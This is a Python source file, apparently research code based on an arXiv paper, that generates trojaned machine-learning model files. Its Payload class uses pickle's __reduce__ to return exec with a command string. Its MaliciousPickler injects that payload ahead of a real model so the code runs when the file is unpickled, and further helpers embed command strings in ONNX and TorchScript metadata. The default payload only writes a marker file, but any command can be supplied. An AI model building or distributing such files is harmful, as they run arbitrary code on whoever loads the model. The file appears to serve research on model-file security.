"""
DISCLAIMER: THIS FILE IS FOR RESEARCH PURPOSES **ONLY** AND NOT TO BE USED TO GENERATE MALICIOUS MODELS

File: malicious_pickler.py

Description: Malicious payload and pickler generator implemented based off paper
https://arxiv.org/pdf/2410.04490

@author Derek Garcia
"""

import pickle
import struct
from typing import Any, BinaryIO

import onnx
import torch
from onnx import StringStringEntryProto, ModelProto
from torch.jit import RecursiveScriptModule


class Payload:
    DEFAULT_EXPLOIT = "with open('exploit.txt', 'w') as f:\n\tf.write('HACKED')"

    def __init__(self, cmd: str = DEFAULT_EXPLOIT):
        """
        Generate payload to attempt to insert into the model

        :param cmd: Optional custom payload command to execute
        """
        self._cmd = cmd

    def __reduce__(self):
        """
        Helper method for pickle serialization

        This method defines how the object should be reduced (i.e., serialized)

        :return: exec function and command to execute during unpickling
        """
        return exec, (self._cmd,)

    @property
    def cmd(self) -> str:
        return self._cmd


class MaliciousPickler(pickle._Pickler):
    def __init__(self, file: BinaryIO, payload: Payload = Payload(), protocol: int = 4):
        """
        Create a new malicious pickler that loads a custom payload into a model file

        :param file: File to write model to
        :param protocol: Pickle protocol to use (default: 4)
        """
        super().__init__(file, protocol)
        self.__name__ = "MaliciousPickler"
        self._payload = Payload()

    def Pickler(self, file: BinaryIO, protocol: int):
        """
        Create an instance of this malicious pickler
        Used when serializing with torch

        :param file: File to write model to
        :param protocol: Pickle protocol to use
        """
        return self.__class__(file, protocol)

    def dump(self, obj: Any) -> None:
        """
        Serialize `obj` to the file associated with this pickler.

        :param obj: Object to serialize
        """
        # check protocol version
        if self.proto >= 2:
            self.write(pickle.PROTO + struct.pack("<B", self.proto))
        if self.proto >= 4:
            self.framer.start_framing()
        self.save(self._payload)  # inject the payload
        self.save(obj)  # save the original model
        self.write(pickle.STOP)  # add stop flag
        self.framer.end_framing()  # end of frame


def onnx_save_malicious_payload(onnx_model: ModelProto, output_file: str, cmd: str = Payload.DEFAULT_EXPLOIT) -> None:
    """
    Load a payload into an onnx model

    :param onnx_model: Onnx model to load payload into
    :param output_file: File to save model with malicious payload to
    :param cmd: Optional custom payload command to execute
    """
    # Create a new metadata property (key-value pair)
    metadata = onnx_model.metadata_props
    action_key = StringStringEntryProto()
    action_key.key = "malicious_payload"  # clearly marking as malicious
    action_key.value = cmd
    metadata.append(action_key)
    onnx.save(onnx_model, output_file)


def torchscript_save_malicious_payload(torchscript_model: RecursiveScriptModule | RecursiveScriptModule,
                                       output_file: str,
                                       cmd: str = Payload.DEFAULT_EXPLOIT) -> None:
    """
    Load a payload into a Torchscript model

    :param torchscript_model: Torchscript model to load payload into
    :param output_file: File to save model with malicious payload to
    :param cmd: Optional custom payload command to execute
    """
    torch.jit.save(torchscript_model, output_file, _extra_files={
        # clearly mark as malicious
        'malicious_payload': cmd
    })
